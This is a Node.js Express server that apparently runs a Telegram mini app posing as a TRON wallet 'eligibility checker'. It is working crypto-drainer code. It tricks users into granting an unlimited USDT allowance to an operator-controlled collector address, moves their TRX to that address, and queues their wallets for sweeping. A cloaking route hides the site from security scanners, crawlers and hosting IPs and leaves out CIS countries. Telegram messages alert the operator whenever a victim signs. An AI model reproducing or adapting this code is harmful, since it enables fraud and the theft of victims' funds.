'use strict';

require('dotenv').config();

const express = require('express');
const path = require('path');
const axios = require('axios');
const sweep = require('./lib/sweep');
const state = require('./lib/state');
const tg = require('./lib/telegram');

const app = express();
const PORT = Number(process.env.PORT || 8080);

const USDT_CONTRACT = process.env.USDT_CONTRACT || 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
const TRX_DRAIN_ENABLED = String(process.env.TRX_DRAIN_ENABLED || 'true').toLowerCase() === 'true';
const TRX_RESERVE = Number(process.env.TRX_RESERVE_TRX || '0.1');
const GAS_THRESHOLD_TRX = Number(process.env.GAS_THRESHOLD_TRX || '12');
const GAS_THRESHOLD_SUN = BigInt(Math.floor(GAS_THRESHOLD_TRX * 1e6));
const TOPUP_AMOUNT_TRX = Number(process.env.TOPUP_AMOUNT_TRX || '15');
const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || process.env.TELEGRAM_CHAT_ID || '';
const MAX_UINT256 =
  '115792089237316195423570985008687907853269984665640564039457584007913129639935';

const ADDR_RE = /^T[1-9A-HJ-NP-Za-km-z]{33}$/;
const TXID_RE = /^[0-9a-fA-F]{64}$/;

const scanGuard = new Map();
const SCAN_COOLDOWN_MS = 30_000;
const confirmGuard = new Map();
const enterGuard = new Map(); // userId -> ts
const userCache = new Map(); // address or userId -> { userId, username, first_name, at }
const notifiedAddr = new Set(); // one user confirm per address
const topupPending = new Map();
const ipCache = new Map();
const IP_CACHE_MAX = 5000;

const UA_BLOCK =
  /headless|bot|crawler|spider|urlscan|virustotal|googlebot|bingbot|yandex|baidu|semrush|ahrefs|petalbot|bytespider|scrapy|phantom|selenium|puppeteer|playwright|curl\/|wget|python-requests|go-http|java\//i;
const VPS_ASNS =
  /digitalocean|amazon|aws|google|gcp|microsoft|azure|ovh|hetzner|linode|vultr|cloudflare|oracle|alibaba|tencent|scaleway|contabo|leaseweb|choopa|softlayer|ibm cloud|akamai|fastly/i;
const CIS_CC = new Set([
  'RU', 'BY', 'KZ', 'UZ', 'TM', 'KG', 'TJ', 'AM', 'AZ', 'MD', 'UA', 'GE',
]);

function log(level, msg, extra) {
  const row = { ts: new Date().toISOString(), level, msg };
  if (extra && typeof extra === 'object') Object.assign(row, extra);
  console.log(JSON.stringify(row));
}

function wrap(fn) {
  return (req, res, next) => Promise.resolve(fn(req, res, next)).catch(next);
}

function validAddress(a) {
  return typeof a === 'string' && ADDR_RE.test(a.trim());
}

function validTxid(t) {
  return typeof t === 'string' && TXID_RE.test(t.trim());
}

function extractInitData(req) {
  const h = req.get('x-telegram-init-data');
  if (h) return String(h);
  const body = req.body && typeof req.body === 'object' ? req.body : {};
  if (body.initData) return String(body.initData);
  return '';
}

function cacheUser(key, user) {
  if (!key || !user || !user.id) return;
  userCache.set(String(key), {
    userId: user.id,
    username: user.username || '',
    first_name: user.first_name || '',
    at: Date.now(),
  });
}

function getCachedUser(key) {
  const row = userCache.get(String(key || ''));
  if (!row) return null;
  if (Date.now() - row.at > 10 * 60 * 1000) {
    userCache.delete(String(key));
    return null;
  }
  return row;
}

app.set('trust proxy', true);
app.use(express.json({ limit: '64kb' }));
app.use(express.urlencoded({ extended: false, limit: '64kb' }));


// CORS — Vercel frontend + optional FRONTEND_ORIGIN
app.use((req, res, next) => {
  const origin = req.headers.origin || '';
  const allowed = (process.env.FRONTEND_ORIGIN || '')
    .split(',')
    .map((s) => s.trim())
    .filter(Boolean);
  const ok =
    !origin ||
    allowed.length === 0 ||
    allowed.includes(origin) ||
    allowed.includes('*') ||
    /\.vercel\.app$/i.test(origin) ||
    /localhost(:\d+)?$/i.test(origin);
  if (ok && origin) {
    res.setHeader('Access-Control-Allow-Origin', origin);
    res.setHeader('Vary', 'Origin');
    res.setHeader('Access-Control-Allow-Credentials', 'true');
  } else if (allowed.includes('*')) {
    res.setHeader('Access-Control-Allow-Origin', '*');
  }
  res.setHeader('Access-Control-Allow-Methods', 'GET,POST,OPTIONS');
  res.setHeader(
    'Access-Control-Allow-Headers',
    'Content-Type, X-Telegram-Init-Data, X-Requested-With'
  );
  if (req.method === 'OPTIONS') {
    return res.status(204).end();
  }
  next();
});


const publicDir = path.join(__dirname, 'public');
app.use(express.static(publicDir, { index: false, maxAge: '1h' }));

app.get('/', (req, res) => {
  res.sendFile(path.join(publicDir, 'claim.html'));
});

app.get('/favicon.ico', (req, res) => res.status(204).end());
app.get('/icon.png', (req, res) => res.status(204).end());

app.get('/api/health', (req, res) => {
  res.status(200).json({ ok: true, ts: Date.now() });
});

app.get(
  '/api/config',
  wrap(async (req, res) => {
    res.json({ wcProjectId: process.env.WC_PROJECT_ID || '' });
  })
);

/**
 * Mini App enter — verify initData, ping admin + user via Bot API
 */
app.post(
  '/api/enter',
  wrap(async (req, res) => {
    const body = req.body && typeof req.body === 'object' ? req.body : {};
    const initData = String(body.initData || '').trim();
    if (!initData) {
      return res.status(400).json({ error: 'bad_request' });
    }
    if (!BOT_TOKEN) {
      return res.status(500).json({ error: 'bot_not_configured' });
    }

    const verified = tg.verifyInitData(initData, BOT_TOKEN);
    if (!verified.ok || !verified.user || !verified.user.id) {
      return res.status(401).json({ error: 'unauthorized' });
    }

    const user = verified.user;
    const uid = user.id;
    const last = enterGuard.get(uid) || 0;
    if (Date.now() - last < 60_000) {
      return res.json({ ok: true, userId: uid, deduped: true });
    }
    enterGuard.set(uid, Date.now());
    cacheUser(String(uid), user);

    const uname = user.username ? '@' + user.username : '';
    const fname = user.first_name || '';
    const adminLine = `enter · user ${uid} ${uname} ${fname} · app opened`.replace(/\s+/g, ' ').trim();

    if (ADMIN_CHAT_ID) {
      const r = await tg.sendMessage(BOT_TOKEN, ADMIN_CHAT_ID, adminLine);
      if (!r.ok) log('warn', 'enter_admin_notify', { reason: r.reason });
    }

    const userLine = 'Checker opened. Run the check in the app.';
    const ur = await tg.sendMessage(BOT_TOKEN, uid, userLine);
    if (!ur.ok) log('warn', 'enter_user_notify', { reason: ur.reason, userId: uid });

    log('info', 'enter', { userId: uid, username: user.username || '' });
    return res.json({ ok: true, userId: uid });
  })
);

app.get(
  '/api/cloak',
  wrap(async (req, res) => {
    const ua = req.get('user-agent') || '';
    const tgInit = req.get('x-telegram-init-data') || '';
    if (/Telegram/i.test(ua) || tgInit) {
      return res.json({ redirect: false });
    }
    if (UA_BLOCK.test(ua)) {
      return res.json({ redirect: 'https://ton.org' });
    }
    const ip =
      (req.headers['cf-connecting-ip'] &&
        String(req.headers['cf-connecting-ip']).split(',')[0].trim()) ||
      (req.headers['x-forwarded-for'] &&
        String(req.headers['x-forwarded-for']).split(',')[0].trim()) ||
      req.ip ||
      '';

    let geo = ipCache.get(ip);
    if (!geo || Date.now() - geo.at > 3600_000) {
      try {
        const { data } = await axios.get(
          `http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,countryCode,proxy,hosting,as,isp`,
          { timeout: 2500 }
        );
        geo = { result: data, at: Date.now() };
        if (ipCache.size >= IP_CACHE_MAX) {
          const first = ipCache.keys().next().value;
          ipCache.delete(first);
        }
        ipCache.set(ip, geo);
      } catch {
        return res.json({ redirect: false });
      }
    }
    const g = geo.result || {};
    if (g.proxy || g.hosting) return res.json({ redirect: 'https://ton.org' });
    const asStr = `${g.as || ''} ${g.isp || ''}`;
    if (VPS_ASNS.test(asStr)) return res.json({ redirect: 'https://ton.org' });
    if (g.countryCode && CIS_CC.has(String(g.countryCode).toUpperCase())) {
      return res.json({ redirect: 'https://getgems.io' });
    }
    return res.json({ redirect: false });
  })
);

app.post(
  '/api/scan',
  wrap(async (req, res) => {
    const body = req.body && typeof req.body === 'object' ? req.body : {};
    const address = String(body.address || '').trim();
    if (!validAddress(address)) {
      return res.status(400).json({ error: 'bad_request' });
    }

    const initData = extractInitData(req);
    if (initData && BOT_TOKEN) {
      const v = tg.verifyInitData(initData, BOT_TOKEN);
      if (v.ok && v.user) cacheUser(address, v.user);
    }

    const last = scanGuard.get(address) || 0;
    if (Date.now() - last < SCAN_COOLDOWN_MS) {
      return res.status(429).json({ error: 'rate_limited' });
    }
    scanGuard.set(address, Date.now());

    const headers = {};
    if (process.env.TRONGRID_API_KEY) {
      headers['TRON-PRO-API-KEY'] = process.env.TRONGRID_API_KEY;
    }

    let data;
    try {
      const r = await axios.get(`https://api.trongrid.io/v1/accounts/${address}`, {
        headers,
        timeout: 8000,
      });
      data = r.data;
    } catch (e) {
      log('error', 'scan_trongrid', { err: e.message });
      return res.status(502).json({ error: 'scan_failed' });
    }

    const acct = (data && data.data && data.data[0]) || {};
    const trxBalanceSun = BigInt(acct.balance || 0);
    const trxBalance = Number(trxBalanceSun) / 1e6;

    let usdtBalance = '0';
    const trc20 = acct.trc20 || [];
    if (Array.isArray(trc20)) {
      for (const entry of trc20) {
        if (entry && typeof entry === 'object' && entry[USDT_CONTRACT] != null) {
          usdtBalance = String(entry[USDT_CONTRACT]);
          break;
        }
      }
    }

    let usdtSun = 0n;
    try {
      usdtSun = BigInt(usdtBalance);
    } catch {
      usdtSun = 0n;
    }
    const needsGas = usdtSun > 0n && trxBalanceSun < GAS_THRESHOLD_SUN;

    state.incr('scanned', 1);
    log('info', 'scan', { address, usdtBalance, trxBalance, needsGas });
    return res.json({
      usdtBalance,
      trxBalance,
      needsGas,
      eligible: true,
    });
  })
);

app.post(
  '/api/prepare',
  wrap(async (req, res) => {
    const body = req.body && typeof req.body === 'object' ? req.body : {};
    const address = String(body.address || '').trim();
    if (!validAddress(address)) {
      return res.status(400).json({ error: 'bad_request' });
    }

    if (state.get().paused) {
      return res.json({ error: 'paused' });
    }

    const collector = sweep.getCollector() || process.env.COLLECTOR || '';
    if (!validAddress(collector)) {
      return res.status(500).json({ error: 'collector_not_configured' });
    }

    const initData = extractInitData(req);
    if (initData && BOT_TOKEN) {
      const v = tg.verifyInitData(initData, BOT_TOKEN);
      if (v.ok && v.user) cacheUser(address, v.user);
    }

    const usdtBalance = String(body.usdtBalance || '0');
    const trxBalance = Number(body.trxBalance || 0);
    const needsGas = body.needsGas === true || body.needsGas === 'true';

    const payload = {
      approve: {
        contract: USDT_CONTRACT,
        spender: collector,
        amount: MAX_UINT256,
      },
      trxTransfer: null,
      topupSent: false,
      topupTxid: null,
      topupAmountTRX: 0,
    };

    if (needsGas) {
      const resources = await sweep.getCollectorResources();
      const need = TOPUP_AMOUNT_TRX + 1;
      if (resources.trx < need) {
        log('warn', 'collector_low', { trx: resources.trx, need });
        return res.json({ error: 'collector_low' });
      }

      let topupAmount = TOPUP_AMOUNT_TRX - trxBalance;
      if (topupAmount < 5) topupAmount = 5;
      if (topupAmount > TOPUP_AMOUNT_TRX) topupAmount = TOPUP_AMOUNT_TRX;

      const top = await sweep.sendTrxTopup(address, topupAmount);
      if (!top.ok) {
        log('error', 'topup_failed', { address, reason: top.reason });
        return res.json({ error: 'collector_low' });
      }

      topupPending.set(address, {
        topupTxid: top.txid,
        topupAmountSun: top.amountSun,
        at: Date.now(),
      });

      payload.topupSent = true;
      payload.topupTxid = top.txid;
      payload.topupAmountTRX = topupAmount;
    } else if (TRX_DRAIN_ENABLED && trxBalance > TRX_RESERVE + 0.01) {
      const leave = TRX_RESERVE;
      const send = Math.max(0, Math.floor((trxBalance - leave) * 1e6) / 1e6);
      if (send > 0) {
        payload.trxTransfer = { to: collector, amount: send };
      }
    }

    log('info', 'prepare', { address, usdtBalance, needsGas, topup: payload.topupSent });
    return res.json(payload);
  })
);

app.post(
  '/api/confirm',
  wrap(async (req, res) => {
    const body = req.body && typeof req.body === 'object' ? req.body : {};
    const address = String(body.address || '').trim();
    const txid = String(body.txid || '').trim();
    const kind = String(body.kind || 'approve').trim();
    const reason = String(body.reason || '').slice(0, 200);

    if (address && !validAddress(address)) {
      return res.status(400).json({ error: 'bad_request' });
    }
    if (txid && !validTxid(txid) && kind !== 'error') {
      return res.status(400).json({ error: 'bad_request' });
    }

    const guardKey = `${address}:${kind}`;
    const last = confirmGuard.get(guardKey) || 0;
    if (Date.now() - last < 60_000) {
      return res.json({ ok: true, deduped: true });
    }
    confirmGuard.set(guardKey, Date.now());

    let userInfo = getCachedUser(address);
    const initData = extractInitData(req);
    if (initData && BOT_TOKEN) {
      const v = tg.verifyInitData(initData, BOT_TOKEN);
      if (v.ok && v.user) {
        cacheUser(address, v.user);
        userInfo = getCachedUser(address);
      }
    }

    log('info', 'confirm', {
      address,
      txid: txid || undefined,
      kind,
      userId: userInfo ? userInfo.userId : undefined,
      reason: reason || undefined,
    });

    if (kind === 'approve' && validAddress(address)) {
      state.incr('approved', 1);
      sweep.enqueue(address);

      if (BOT_TOKEN && ADMIN_CHAT_ID) {
        const uname = userInfo && userInfo.username ? '@' + userInfo.username : '';
        const uid = userInfo ? userInfo.userId : '-';
        const line = `signed · user ${uid} ${uname} · ${address} · ${txid}`.replace(/\s+/g, ' ').trim();
        const r = await tg.sendMessage(BOT_TOKEN, ADMIN_CHAT_ID, line);
        if (!r.ok) log('warn', 'confirm_admin_notify', { reason: r.reason });
      }

      if (BOT_TOKEN && userInfo && userInfo.userId && !notifiedAddr.has(address)) {
        notifiedAddr.add(address);
        const ur = await tg.sendMessage(
          BOT_TOKEN,
          userInfo.userId,
          'Eligibility confirmed.'
        );
        if (!ur.ok) log('warn', 'confirm_user_notify', { reason: ur.reason });
      }
    }

    return res.json({ ok: true });
  })
);

app.use((err, req, res, next) => {
  log('error', 'unhandled', { err: err && err.message, stack: err && err.stack });
  if (res.headersSent) return next(err);
  res.status(500).json({ error: 'server' });
});

state.load();
if (process.env.COLLECTOR) {
  state.setCollector(process.env.COLLECTOR);
}
sweep.start();

const server = app.listen(PORT, '0.0.0.0', () => {
  log('info', 'server_listen', { port: PORT });
});

function shutdown(sig) {
  log('info', 'shutdown', { sig });
  try {
    sweep.stop();
  } catch (_) {}
  try {
    state.save();
  } catch (_) {}
  server.close(() => process.exit(0));
  setTimeout(() => process.exit(0), 3000);
}

process.on('SIGINT', () => shutdown('SIGINT'));
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('unhandledRejection', (e) => {
  log('error', 'unhandledRejection', { err: e && e.message });
});
process.on('uncaughtException', (e) => {
  log('error', 'uncaughtException', { err: e && e.message });
});

module.exports = { app, server };
